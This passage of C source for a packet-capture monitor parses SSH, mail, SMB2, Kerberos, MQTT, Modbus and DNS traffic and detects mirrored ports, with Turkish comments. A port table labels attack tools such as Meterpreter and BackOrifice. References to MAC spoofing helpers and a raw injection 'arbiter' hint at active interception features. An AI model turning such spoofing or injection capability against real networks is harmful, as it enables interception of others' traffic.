        if (mn) {
            snprintf(pkt->info, sizeof(pkt->info), "SSH %s (%d bytes)", mn, len);
            add_layer(pkt, LAYER_SSH, "Secure Shell", pkt->info, base_off, len,
                      "Message: %s (%d)", mn, mtype);
            return;
        }
    }
    snprintf(pkt->info, sizeof(pkt->info), "Encrypted packet (%d bytes)", len);
    add_layer(pkt, LAYER_SSH, "Secure Shell", pkt->info, base_off, len,
              "Encrypted SSH (%d bytes)", len);
}

/* ---------- FTP ---------- */
static void dissect_ftp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "FTP", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_FTP, "File Transfer Protocol", pkt->info, base_off, len, "%s", line);
}

/* ---------- SMTP ---------- */
static void dissect_smtp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "SMTP", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_SMTP, "Simple Mail Transfer Protocol", pkt->info, base_off, len, "%s", line);
}

/* ---------- POP3 ---------- */
static void dissect_pop3(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "POP3", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_POP3, "Post Office Protocol v3", pkt->info, base_off, len, "%s", line);
}

/* ---------- IMAP ---------- */
static void dissect_imap(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    char line[256];
    int copy_len = (len < 255) ? len : 255;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    char *cr = strpbrk(line, "\r\n");
    if (cr) *cr = '\0';

    strncpy(pkt->protocol, "IMAP", sizeof(pkt->protocol) - 1);
    strncpy(pkt->info, line, sizeof(pkt->info) - 1);
    add_layer(pkt, LAYER_IMAP, "Internet Message Access Protocol", pkt->info, base_off, len, "%s", line);
}

/* ---------- RDP ---------- */
static void dissect_rdp(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    strncpy(pkt->protocol, "RDP", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "RDP data (%d bytes)", len);
    add_layer(pkt, LAYER_RDP, "Remote Desktop Protocol", pkt->info, base_off, len,
              "Length: %d bytes", len);
}

/* ---------- VNC ---------- */
static void dissect_vnc(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    strncpy(pkt->protocol, "VNC", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "VNC data (%d bytes)", len);
    add_layer(pkt, LAYER_VNC, "Virtual Network Computing", pkt->info, base_off, len,
              "Length: %d bytes", len);
}

/* ---------- STUN ---------- */
static void dissect_stun(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 20) return;
    int type = (data[0] << 8) | data[1];
    uint32_t magic = ((uint32_t)data[4] << 24) | ((uint32_t)data[5] << 16) |
                     ((uint32_t)data[6] << 8)  |  (uint32_t)data[7];

    if (magic != 0x2112A442u) return; // STUN magic cookie

    const char *tstr = "";
    switch (type) {
        case 0x0001: tstr = "Binding Request"; break;
        case 0x0101: tstr = "Binding Response"; break;
        case 0x0111: tstr = "Binding Error"; break;
        default: tstr = "Other"; break;
    }

    strncpy(pkt->protocol, "STUN", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s", tstr);
    add_layer(pkt, LAYER_STUN, "Session Traversal Utilities for NAT", pkt->info, base_off, len,
              "Type: 0x%04x (%s)\nMagic Cookie: 0x%08x", type, tstr, magic);
}

/* ---------- Raw Text / Unknown ---------- */

/* ==================================================================
 *   Sprint 3: SMB2/SMB3, Kerberos, MQTT, Modbus TCP dissector'lari
 * ================================================================== */

static const char *smb2_cmd_name(int cmd) {
    switch (cmd) {
        case 0x0000: return "NEGOTIATE";
        case 0x0001: return "SESSION_SETUP";
        case 0x0002: return "LOGOFF";
        case 0x0003: return "TREE_CONNECT";
        case 0x0004: return "TREE_DISCONNECT";
        case 0x0005: return "CREATE";
        case 0x0006: return "CLOSE";
        case 0x0007: return "FLUSH";
        case 0x0008: return "READ";
        case 0x0009: return "WRITE";
        case 0x000A: return "LOCK";
        case 0x000B: return "IOCTL";
        case 0x000C: return "CANCEL";
        case 0x000D: return "ECHO";
        case 0x000E: return "QUERY_DIRECTORY";
        case 0x000F: return "CHANGE_NOTIFY";
        case 0x0010: return "QUERY_INFO";
        case 0x0011: return "SET_INFO";
        default:     return "UNKNOWN";
    }
}

static void smb_utf16le_to_ascii(const u_char *src, int srclen, char *out, int outsz) {
    int j = 0;
    for (int i = 0; i + 1 < srclen && j < outsz - 1; i += 2) {
        unsigned char lo = src[i], hi = src[i + 1];
        if (lo == 0 && hi == 0) break;
        if (hi == 0 && lo >= 32 && lo < 127) out[j++] = (char)lo;
        else if (hi == 0) out[j++] = '.';
        else out[j++] = '?';
    }
    out[j] = '\0';
}

/* ---------- SMB2 / SMB3 (TCP/445) ---------- */
static void dissect_smb2(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 8) return;
    /* NetBIOS Session Service basligi: 0x00 + 3 bayt uzunluk */
    int off = (data[0] == 0x00 && len >= 68) ? 4 : 0;
    if (off + 64 > len) return;
    const u_char *s = data + off;
    if (s[0] == 0xFF && s[1] == 'S' && s[2] == 'M' && s[3] == 'B') {
        strncpy(pkt->protocol, "SMB1", sizeof(pkt->protocol) - 1);
        snprintf(pkt->info, sizeof(pkt->info), "SMB1 (outdated) Len=%d", len);
        add_layer(pkt, LAYER_SMB2, "SMB (SMB1)", pkt->info, base_off, len,
                  "Legacy SMB1 (0xFF SMB)");
        return;
    }
    if (!(s[0] == 0xFE && s[1] == 'S' && s[2] == 'M' && s[3] == 'B')) return;

    /* SMB2 alanlari little-endian */
    int status = (int)((uint32_t)s[8] | ((uint32_t)s[9] << 8) |
                       ((uint32_t)s[10] << 16) | ((uint32_t)s[11] << 24));
    int cmd = s[12] | (s[13] << 8);
    int flags = (int)((uint32_t)s[16] | ((uint32_t)s[17] << 8) |
                      ((uint32_t)s[18] << 16) | ((uint32_t)s[19] << 24));
    unsigned long long msgid = 0;
    for (int i = 7; i >= 0; i--) msgid = (msgid << 8) | s[24 + i];
    int is_resp = (flags & 0x00000001) != 0;
    const char *cn = smb2_cmd_name(cmd);
    char extra[200] = "";

    if (cmd == 0x0003 && !is_resp && off + 64 + 8 <= len) {
        /* TREE_CONNECT: PathOffset(2) @+4, PathLength(2) @+6 (SMB2 basina gore) */
        int poff = s[64 + 4] | (s[64 + 5] << 8);
        int plen = s[64 + 6] | (s[64 + 7] << 8);
        if (poff > 0 && plen > 0 && plen < 512 && off + poff + plen <= len) {
            char path[128];
            smb_utf16le_to_ascii(data + off + poff, plen, path, sizeof(path));
            snprintf(extra, sizeof(extra), " path=%s", path);
        }
    } else if (cmd == 0x0005 && !is_resp && off + 64 + 48 <= len) {
        /* CREATE: NameOffset(2) @+44, NameLength(2) @+46 */
        int noff = s[64 + 44] | (s[64 + 45] << 8);
        int nlen = s[64 + 46] | (s[64 + 47] << 8);
        if (noff > 0 && nlen > 0 && nlen < 512 && off + noff + nlen <= len) {
            char name[128];
            smb_utf16le_to_ascii(data + off + noff, nlen, name, sizeof(name));
            snprintf(extra, sizeof(extra), " file=%s", name);
        }
    } else if (cmd == 0x0000) {
        if (!is_resp && off + 64 + 38 <= len) {
            int dc = s[64 + 2] | (s[64 + 3] << 8);
            int dialect = (dc > 0) ? (s[64 + 36] | (s[64 + 37] << 8)) : 0;
            if (dialect) snprintf(extra, sizeof(extra), " dialects=%d first=0x%04x", dc, dialect);
        } else if (is_resp && off + 64 + 6 <= len) {
            int dialect = s[64 + 4] | (s[64 + 5] << 8);
            snprintf(extra, sizeof(extra), " dialect=0x%04x", dialect);
        }
    } else if (cmd == 0x0001) {
        for (int i = off + 64; i + 8 <= len; i++) {
            if (memcmp(data + i, "NTLMSSP\0", 8) == 0) {
                snprintf(extra, sizeof(extra), " NTLMSSP");
                break;
            }
        }
    }

    strncpy(pkt->protocol, "SMB2", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "SMB2 %s %s%s Len=%d", cn,
             is_resp ? "Response" : "Request", extra, len);
    add_layer(pkt, LAYER_SMB2, "SMB2/SMB3", pkt->info, base_off, len,
              "Command: 0x%04x (%s)\nResponse: %d\nStatus: 0x%08x\nMessageId: %llu%s",
              cmd, cn, is_resp, status, msgid, extra);
}

/* ---------- Kerberos (TCP/UDP 88) ---------- */
static void dissect_kerberos(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 2) return;
    int off = 0;
    /* TCP: 4 bayt uzunluk oneki (DER 0x6X ile basliyorsa) */
    if (len >= 5 && data[0] == 0x00 && data[4] >= 0x60 && data[4] <= 0x7F) off = 4;
    if (off >= len) return;
    unsigned char tag = data[off];
    const char *name = NULL;
    switch (tag) {
        case 0x6A: name = "AS-REQ"; break;
        case 0x6B: name = "AS-REP"; break;
        case 0x6C: name = "TGS-REQ"; break;
        case 0x6D: name = "TGS-REP"; break;
        case 0x6E: name = "AP-REQ"; break;
        case 0x6F: name = "AP-REP"; break;
        case 0x7E: name = "KRB-ERROR"; break;
        default: name = NULL; break;
    }
    if (!name) return;

    /* Basit etype taramasi: INTEGER 23 = RC4-HMAC, 17/18 = AES */
    int rc4 = 0, aes = 0;
    for (int i = off + 2; i + 2 < len; i++) {
        if (data[i] == 0x02 && data[i + 1] == 0x01) {
            if (data[i + 2] == 0x17) rc4 = 1;
            else if (data[i + 2] == 0x11 || data[i + 2] == 0x12) aes = 1;
        }
    }
    strncpy(pkt->protocol, "Kerberos", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s%s%s Len=%d", name,
             rc4 ? " [etype 23 RC4-HMAC]" : "", aes ? " [AES]" : "", len);
    add_layer(pkt, LAYER_KERBEROS, "Kerberos", pkt->info, base_off, len,
              "Message: %s (tag 0x%02x)\nEncryption: %s\nLength: %d",
              name, tag,
              rc4 ? "etype 23 (RC4-HMAC)" : (aes ? "AES" : "not readable"),
              len);
}

/* ---------- MQTT (TCP/1883) ---------- */
static void dissect_mqtt(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 2) return;
    int type = (data[0] >> 4) & 0x0F;
    int flags = data[0] & 0x0F;
    const char *tn = "UNKNOWN";
    switch (type) {
        case 1: tn = "CONNECT"; break;
        case 2: tn = "CONNACK"; break;
        case 3: tn = "PUBLISH"; break;
        case 4: tn = "PUBACK"; break;
        case 5: tn = "PUBREC"; break;
        case 6: tn = "PUBREL"; break;
        case 7: tn = "PUBCOMP"; break;
        case 8: tn = "SUBSCRIBE"; break;
        case 9: tn = "SUBACK"; break;
        case 10: tn = "UNSUBSCRIBE"; break;
        case 11: tn = "UNSUBACK"; break;
        case 12: tn = "PINGREQ"; break;
        case 13: tn = "PINGRESP"; break;
        case 14: tn = "DISCONNECT"; break;
        default: break;
    }
    int pos = 1, mult = 1, rlen = 0;
    while (pos < len && pos <= 4) {
        unsigned char b = data[pos++];
        rlen += (b & 0x7F) * mult;
        if (!(b & 0x80)) break;
        mult *= 128;
    }
    char extra[180] = "";
    if (type == 3 && pos + 2 <= len) {
        int tlen = (data[pos] << 8) | data[pos + 1];
        if (tlen > 0 && tlen < 128 && pos + 2 + tlen <= len) {
            char topic[128];
            memcpy(topic, data + pos + 2, (size_t)tlen);
            topic[tlen] = '\0';
            snprintf(extra, sizeof(extra), " topic=%s qos=%d", topic, (flags >> 1) & 3);
        }
    } else if (type == 1 && pos + 2 <= len) {
        int plen = (data[pos] << 8) | data[pos + 1];
        if (plen >= 4 && pos + 2 + plen <= len && pos + 6 < len &&
            memcmp(data + pos + 2, "MQTT", 4) == 0) {
            int lvl = data[pos + 6];
            int p = pos + 2 + plen + 4;   /* client id uzunlugu */
            if (p + 2 <= len) {
                int clen = (data[p] << 8) | data[p + 1];
                if (clen > 0 && clen < 128 && p + 2 + clen <= len) {
                    char cid[128];
                    memcpy(cid, data + p + 2, (size_t)clen);
                    cid[clen] = '\0';
                    snprintf(extra, sizeof(extra), " v%d clientid=%s", lvl, cid);
                }
            }
        }
    } else if (type == 8 && pos + 4 <= len) {
        int tlen = (data[pos + 2] << 8) | data[pos + 3];
        if (tlen > 0 && tlen < 128 && pos + 4 + tlen <= len) {
            char topic[128];
            memcpy(topic, data + pos + 4, (size_t)tlen);
            topic[tlen] = '\0';
            snprintf(extra, sizeof(extra), " filter=%s", topic);
        }
    }
    strncpy(pkt->protocol, "MQTT", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "%s%s RemLen=%d", tn, extra, rlen);
    add_layer(pkt, LAYER_MQTT, "MQTT", pkt->info, base_off, len,
              "Type: %d (%s)\nFlags: 0x%x\nRemaining Length: %d%s",
              type, tn, flags, rlen, extra);
}

/* ---------- Modbus TCP (TCP/502) ---------- */
static void dissect_modbus(PacketRecord *pkt, const u_char *data, int len, int base_off) {
    if (len < 8) return;
    int tid = (data[0] << 8) | data[1];
    int pid = (data[2] << 8) | data[3];
    int mlen = (data[4] << 8) | data[5];
    int unit = data[6];
    int fc = data[7];
    if (pid != 0) return;

    const char *fn = "Unknown";
    switch (fc) {
        case 1: fn = "Read Coils"; break;
        case 2: fn = "Read Discrete Inputs"; break;
        case 3: fn = "Read Holding Registers"; break;
        case 4: fn = "Read Input Registers"; break;
        case 5: fn = "Write Single Coil"; break;
        case 6: fn = "Write Single Register"; break;
        case 7: fn = "Read Exception Status"; break;
        case 15: fn = "Write Multiple Coils"; break;
        case 16: fn = "Write Multiple Registers"; break;
        case 17: fn = "Report Server ID"; break;
        case 20: fn = "Read File Record"; break;
        case 21: fn = "Write File Record"; break;
        case 22: fn = "Mask Write Register"; break;
        case 23: fn = "Read/Write Multiple Registers"; break;
        case 43: fn = "Read Device Identification"; break;
        default: break;
    }
    char extra[96] = "";
    if ((fc == 3 || fc == 4 || fc == 6 || fc == 16 || fc == 23) && len >= 12) {
        int addr = (data[8] << 8) | data[9];
        int qty = (data[10] << 8) | data[11];
        if (fc == 6) snprintf(extra, sizeof(extra), " reg=%d val=%d", addr, qty);
        else snprintf(extra, sizeof(extra), " start=%d qty=%d", addr, qty);
    }
    strncpy(pkt->protocol, "Modbus", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "Modbus/TCP FC=%d (%s) unit=%d%s",
             fc, fn, unit, extra);
    add_layer(pkt, LAYER_MODBUS, "Modbus TCP", pkt->info, base_off, len,
              "Transaction ID: %d\nProtocol ID: %d\nLength: %d\nUnit ID: %d\n"
              "Function: %d (%s)%s",
              tid, pid, mlen, unit, fc, fn, extra);
}

static void dissect_raw_text(PacketRecord *pkt, const u_char *data, int len, int base_off, int sport, int dport) {
    /* Sadece yazdırılabilir karakter içeriyorsa text olarak göster */
    int printable = 0;
    for (int i = 0; i < len && i < 64; i++) {
        if (data[i] >= 32 && data[i] <= 126) printable++;
    }
    if (printable < len / 2) return;  // binary gibi duruyor, atla

    char line[128];
    int copy_len = (len < 127) ? len : 127;
    memcpy(line, data, copy_len);
    line[copy_len] = '\0';
    /* Non-printable'ları nokta yap */
    for (int i = 0; line[i]; i++) {
        if (line[i] < 32 || line[i] > 126) line[i] = '.';
    }

    strncpy(pkt->protocol, "DATA", sizeof(pkt->protocol) - 1);
    snprintf(pkt->info, sizeof(pkt->info), "Raw data: \"%s\"", line);
    add_layer(pkt, LAYER_DATA, "Data", pkt->info, base_off, len,
              "Port %d → %d\nData (%d bytes): %s", sport, dport, len, line);
}

/* ==================================================================
 *   YARDIMCI FONKSİYONLAR
 * ================================================================== */

const char *svc_name(int port) {
    switch (port) {
        case 20: return "FTP-DATA"; case 21: return "FTP"; case 22: return "SSH";
        case 23: return "Telnet"; case 25: return "SMTP"; case 53: return "DNS";
        case 67: return "DHCP-Server"; case 68: return "DHCP-Client";
        case 69: return "TFTP"; case 80: return "HTTP"; case 110: return "POP3";
        case 123: return "NTP"; case 137: return "NetBIOS-NS"; case 138: return "NetBIOS-DGM";
        case 143: return "IMAP"; case 161: return "SNMP"; case 162: return "SNMP-Trap";
        case 389: return "LDAP"; case 443: return "HTTPS"; case 445: return "SMB";
        case 88: return "Kerberos"; case 502: return "Modbus";
        case 1883: return "MQTT"; case 8883: return "MQTT-TLS";
        case 514: return "Syslog"; case 587: return "SMTP-Submit"; case 636: return "LDAPS";
        case 993: return "IMAPS"; case 995: return "POP3S"; case 1433: return "MSSQL";
        case 1521: return "Oracle"; case 1900: return "SSDP"; case 2049: return "NFS";
        case 3306: return "MySQL"; case 3389: return "RDP"; case 3478: return "STUN";
        case 3479: return "STUN-TURN"; case 3689: return "DAAP"; case 5000: return "Flask";
        case 5353: return "mDNS"; case 5355: return "LLMNR"; case 5432: return "PostgreSQL";
        case 5900: case 5901: return "VNC"; case 6379: return "Redis";
        case 8000: return "HTTP-Alt"; case 8080: return "HTTP-Proxy"; case 8443: return "HTTPS-Alt";
        case 9090: return "Prometheus"; case 27017: return "MongoDB";
        case 4444: return "Meterpreter"; case 5555: return "ADB"; case 31337: return "BackOrifice";
        default: return "?";
    }
}

const char *ip_proto_name(int proto) {
    switch (proto) {
        case 1: return "ICMP"; case 2: return "IGMP"; case 6: return "TCP";
        case 17: return "UDP"; case 41: return "IPv6"; case 47: return "GRE";
        case 50: return "ESP"; case 51: return "AH"; case 89: return "OSPF";
        case 132: return "SCTP"; case 0: return "HOPOPT";
        case 43: return "IPv6-Route"; case 44: return "IPv6-Frag";
        case 58: return "ICMPv6"; case 59: return "NoNext"; case 60: return "IPv6-Opts";
        default: return "Unknown";
    }
}

/* DNS name parser (RFC 1035: follows 0xC0 compression pointers with loop guard) */
static int parse_dns_name(char *out, int out_len, const u_char *data, int off, int max_off) {
    int pos = 0;
    int first = 1;
    int ret_off = off;
    int jumped = 0;
    int jumps = 0;
    while (off < max_off && pos < out_len - 1) {
        int len = data[off++];
        if (len == 0) {
            if (!jumped) ret_off = off;
            break;
        }
        if ((len & 0xC0) == 0xC0) {
            if (off >= max_off) { if (!jumped) ret_off = off; break; }
            int ptr = ((len & 0x3F) << 8) | data[off++];
            if (!jumped) { ret_off = off; jumped = 1; }
            if (ptr >= max_off || ++jumps > 8) break;
            off = ptr;
            continue;
        }
        if (!first && pos < out_len - 1) out[pos++] = '.';
        first = 0;
        if (off + len > max_off) { if (!jumped) ret_off = max_off; break; }
        for (int i = 0; i < len && pos < out_len - 1; i++) {
            char c = (char)data[off + i];
            out[pos++] = (c >= 32 && c <= 126) ? c : '.';
        }
        off += len;
        if (!jumped) ret_off = off;
    }
    out[pos] = '\0';
    return ret_off;
}

/* ==================================================================
 *   SPAN / MIRROR TESPITI + CIHAZ AKTIVITESI + TEK KARE DISSECT
 * ================================================================== */

/* Kendi MAC'imizi ve tum yerel IPv4/IPv6 adreslerimizi arayuzden al */
static int more_named(const char *name);
static void mirror_init_own_mac(const char *iface) {
    int is_any = (iface && strcmp(iface, "any") == 0);
    g_own_mac_mirror_valid = 0;
    const char *real = iface;
    char fallback[MAX_IFACE_LEN] = {0};
    if (!real || !real[0] || is_any) {
        platform_get_default_interface(fallback, sizeof(fallback));
        real = fallback;
    }
    if (real && real[0] && spoof_get_own_mac(real, g_own_mac_mirror) == 0) {
        g_own_mac_mirror_valid = 1;
        fprintf(stderr, "[FULL_MONITOR] Own MAC (mirror detection): %02x:%02x:%02x:%02x:%02x:%02x (%s)\n",
                g_own_mac_mirror[0], g_own_mac_mirror[1], g_own_mac_mirror[2],
                g_own_mac_mirror[3], g_own_mac_mirror[4], g_own_mac_mirror[5], real);
    }
    g_own_ip_monitor_valid = 0;
    g_own_ip_monitor[0] = '\0';
    if (real && real[0] &&
        spoof_get_own_ip(real, g_own_ip_monitor, sizeof(g_own_ip_monitor)) == 0 &&
        g_own_ip_monitor[0]) {
        g_own_ip_monitor_valid = 1;
        fprintf(stderr, "[FULL_MONITOR] Own IPv4 (local TX IDS feed): %s\n",
                g_own_ip_monitor);
    }

    /* Enumerate ALL local IPv4 + IPv6 addresses (primary, aliases, link-local, GUA)
     * so local IPv6 & multi-IPv4 outbound packets are never dropped as MITM relays. */
    pthread_mutex_lock(&g_own_ips_lock);
    g_own_ip_count = 0;
    struct ifaddrs *ifa = NULL;
    if (getifaddrs(&ifa) == 0 && ifa) {
        for (struct ifaddrs *p = ifa; p && g_own_ip_count < OWN_IPS_MAX; p = p->ifa_next) {
            if (!p->ifa_addr) continue;
            if (p->ifa_flags & IFF_LOOPBACK) continue;
            if (!is_any && real && real[0] && strcmp(p->ifa_name, real) != 0 && !more_named(p->ifa_name)) continue;
            int fam = p->ifa_addr->sa_family;
            if (fam == AF_INET) {
                const struct sockaddr_in *s4 = (const struct sockaddr_in *)p->ifa_addr;
                g_own_ips[g_own_ip_count].family = AF_INET;
                memcpy(g_own_ips[g_own_ip_count].addr, &s4->sin_addr, 4);
                g_own_ip_count++;
            } else if (fam == AF_INET6) {
                const struct sockaddr_in6 *s6 = (const struct sockaddr_in6 *)p->ifa_addr;
                g_own_ips[g_own_ip_count].family = AF_INET6;
                memcpy(g_own_ips[g_own_ip_count].addr, &s6->sin6_addr, 16);
                g_own_ip_count++;
            }
        }
        freeifaddrs(ifa);
    }
    pthread_mutex_unlock(&g_own_ips_lock);

    /* Arbiter motoruna ag baglamini besle: ham enjeksiyon arayuzu,
     * kendi MAC (kaynak MAC olarak), kendi IP (yerel TX ayirt etmek icin). */
    if (real && real[0] && strcmp(real, "any") != 0) arbiter_set_iface(real);
    if (g_own_mac_mirror_valid) arbiter_set_own_mac(g_own_mac_mirror);
    if (g_own_ip_monitor_valid) arbiter_set_own_ip(g_own_ip_monitor);
}

static int is_own_local_ip(const char *ip) {
    if (!ip || !ip[0]) return 0;
    if (g_own_ip_monitor_valid && strcmp(ip, g_own_ip_monitor) == 0) return 1;
    uint8_t bin[16];
    int fam = 0;
    if (inet_pton(AF_INET, ip, bin) == 1) fam = AF_INET;
    else if (inet_pton(AF_INET6, ip, bin) == 1) fam = AF_INET6;
    else return 0;
    size_t sz = (fam == AF_INET) ? 4 : 16;
    int hit = 0;
    pthread_mutex_lock(&g_own_ips_lock);
    for (int i = 0; i < g_own_ip_count; i++) {
        if (g_own_ips[i].family == fam && memcmp(g_own_ips[i].addr, bin, sz) == 0) {
            hit = 1;
            break;
        }
    }
    pthread_mutex_unlock(&g_own_ips_lock);
    return hit;
}

static void dissect_raw_ip(PacketRecord *pkt, const u_char *data, int len) {
    if (!pkt || !data || len < 1) return;
    int ver = (data[0] >> 4) & 0x0F;
    if (ver == 4) dissect_ipv4(pkt, data, len, 0);
    else if (ver == 6) dissect_ipv6(pkt, data, len, 0);
}

/* SPAN/mirror algilama: bize gonderilmeyen (foreign) kareleri say.
 * Switch port mirror/SPAN aciksa, baska cihazlar arasindaki kareler de
 * bize tasinir -> dst MAC bizim MAC'imiz degildir. */
static void mirror_note_frame(PacketRecord *pkt) {
    if (!g_own_mac_mirror_valid) return;
    if (!pkt || pkt->dst_mac[0] == '\0') return;
    if (strcmp(pkt->dst_mac, "(us)") == 0) return;   /* SLL: bize gelen */
    if (strcmp(pkt->src_mac, "(us)") == 0) return;   /* SLL: bizden giden */
    unsigned char dm[6];
    if (spoof_parse_mac(pkt->dst_mac, dm) != 0) return;
    if (memcmp(dm, g_own_mac_mirror, 6) == 0) return; /* bize ait */
    if (dm[0] & 0x01) return;                         /* broadcast/multicast sayma */
    __sync_fetch_and_add(&g_foreign_frame_count, 1);
    if (g_foreign_frame_count > 50) g_mirror_suspected = 1;
}

int full_monitor_get_foreign_frame_count(void) {
    return (int)__sync_fetch_and_add(&g_foreign_frame_count, 0);
}

int full_monitor_mirror_suspected(void) {
    return g_mirror_suspected ? 1 : 0;
}

int full_monitor_own_mac(char *out, int max_len) {
    if (!out || max_len <= 0) return -1;
    if (!g_own_mac_mirror_valid) {
        out[0] = '\0';
        return -1;
    }
    snprintf(out, max_len, "%02x:%02x:%02x:%02x:%02x:%02x",
             g_own_mac_mirror[0], g_own_mac_mirror[1], g_own_mac_mirror[2],
             g_own_mac_mirror[3], g_own_mac_mirror[4], g_own_mac_mirror[5]);
    return 0;
}

/* Kare gercekten bizden mi cikti (kaynak MAC = kendi MAC'imiz)?
 * ("(us)" sentinel'i SLL datalink icin 'bizden giden' demektir.) */
static int more_own_mac(const unsigned char mac[6]);
static int own_src_mac(const PacketRecord *pkt) {
    if (!pkt || pkt->src_mac[0] == '\0') return 0;
    if (strcmp(pkt->src_mac, "(us)") == 0) return 1;
    if (!g_own_mac_mirror_valid) return 0;
    unsigned char sm[6];
    if (spoof_parse_mac(pkt->src_mac, sm) != 0) return 0;
    return memcmp(sm, g_own_mac_mirror, 6) == 0 || more_own_mac(sm);
}

/* ---- Cihaz aktivite takibi ---- */
static void act_note(PacketRecord *pkt) {
    if (!pkt) return;
    if (pkt->src_mac[0] == '\0' && pkt->src_ip[0] == '\0' &&
        pkt->dst_ip[0] == '\0') return;
    platform_mutex_lock(&global_lock);
    ActEntry *e = &g_act_ring[g_act_head];
    e->timestamp = pkt->timestamp;
    e->mac[0] = '\0';
    if (pkt->src_mac[0] && strcmp(pkt->src_mac, "(us)") != 0)
        strncpy(e->mac, pkt->src_mac, sizeof(e->mac) - 1);
    strncpy(e->sip, pkt->src_ip, sizeof(e->sip) - 1);
    strncpy(e->dip, pkt->dst_ip, sizeof(e->dip) - 1);
    strncpy(e->proto, pkt->protocol, sizeof(e->proto) - 1);
    g_act_head = (g_act_head + 1) % ACT_RING_SIZE;
    if (g_act_count < ACT_RING_SIZE) g_act_count++;
    platform_mutex_unlock(&global_lock);
}

int full_monitor_device_active(const char *ip, const char *mac, double window_sec) {
    double now = (double)time(NULL);
    platform_mutex_lock(&global_lock);
    int found = 0;
    for (int i = 0; i < g_act_count; i++) {
        int idx = (g_act_head - 1 - i + 2 * ACT_RING_SIZE) % ACT_RING_SIZE;
        ActEntry *e = &g_act_ring[idx];
        if (now - e->timestamp > window_sec) break;  /* en yeni -> en eski */
        if (ip && ip[0] && strcmp(e->sip, ip) == 0) { found = 1; break; }
        if (ip && ip[0] && strcmp(e->dip, ip) == 0) { found = 1; break; }
        if (mac && mac[0] && e->mac[0] && strcmp(e->mac, mac) == 0) { found = 1; break; }
    }
    platform_mutex_unlock(&global_lock);
    return found;
}

int full_monitor_activity_slots(char *out, int max_len) {
    if (!out || max_len <= 0) return 0;
    platform_mutex_lock(&global_lock);
    int n = (g_act_count < 12) ? g_act_count : 12;
    int pos = 0;
    for (int i = 0; i < n && pos < max_len - 1; i++) {
        int idx = (g_act_head - 1 - i + 2 * ACT_RING_SIZE) % ACT_RING_SIZE;
        ActEntry *e = &g_act_ring[idx];
        char chunk[128];
        snprintf(chunk, sizeof(chunk), "%s|%s|%s%s",
                 e->sip[0] ? e->sip : "-", e->mac[0] ? e->mac : "-",
                 e->proto[0] ? e->proto : "-", i < n - 1 ? "," : "");
        int cl = (int)strlen(chunk);
        if (pos + cl >= max_len - 1) break;
        memcpy(out + pos, chunk, cl);
        pos += cl;
    }
    out[pos] = '\0';
    platform_mutex_unlock(&global_lock);
    return n;
}

/* ---- Tek kare dissect (yalitilmis birim testi icin) ---- */
int full_monitor_dissect_frame(int datalink_type, const unsigned char *data,
                               int caplen, PacketRecord *out) {
    if (!out || !data || caplen <= 0) return 0;
    memset(out, 0, sizeof(PacketRecord));
    out->timestamp = (double)time(NULL);
    out->length = caplen;
    if (datalink_type == DLT_LINUX_SLL)
        dissect_linux_sll(out, data, caplen);
    else if (datalink_type == DLT_LINUX_SLL2)
        dissect_linux_sll2(out, data, caplen);
    else if (datalink_type == DLT_RAW || datalink_type == DLT_IPV4 || datalink_type == DLT_IPV6)
        dissect_raw_ip(out, data, caplen);
    else
        dissect_ethernet(out, data, caplen);
    if (out->protocol[0] == '\0') {
        strncpy(out->protocol, "ETH", sizeof(out->protocol) - 1);
        strncpy(out->info, "Ethernet frame", sizeof(out->info) - 1);
    }
    int raw_len = (caplen < MAX_RAW_SIZE) ? caplen : MAX_RAW_SIZE;
    memcpy(out->raw_data, data, raw_len);
    out->raw_len = raw_len;
    return 1;
}

int full_monitor_dissect_frame_sandbox(int datalink_type, const unsigned char *data,
                                       int caplen, PacketRecord *out) {
    g_siphon_sandbox_dissect = 1;
    int rc = full_monitor_dissect_frame(datalink_type, data, caplen, out);
    g_siphon_sandbox_dissect = 0;
    return rc;
}

/* Sprint 3: offline PCAP replay icin tek kare isleyici.
 * Dissect + ring buffer + pasif kesif + istatistik; aktif mudahale YOK. */
int full_monitor_feed_frame(int datalink_type, const unsigned char *data,
                            int caplen, int orig_len, double ts,
                            PacketRecord *out) {
    if (!initialized || !data || caplen <= 0) return 0;
    PacketRecord pkt;
    packet_record_clear(&pkt);
    pkt.timestamp = ts;
    pkt.length = orig_len > 0 ? orig_len : caplen;
    int raw_len = (caplen < MAX_RAW_SIZE) ? caplen : MAX_RAW_SIZE;
    memcpy(pkt.raw_data, data, (size_t)raw_len);
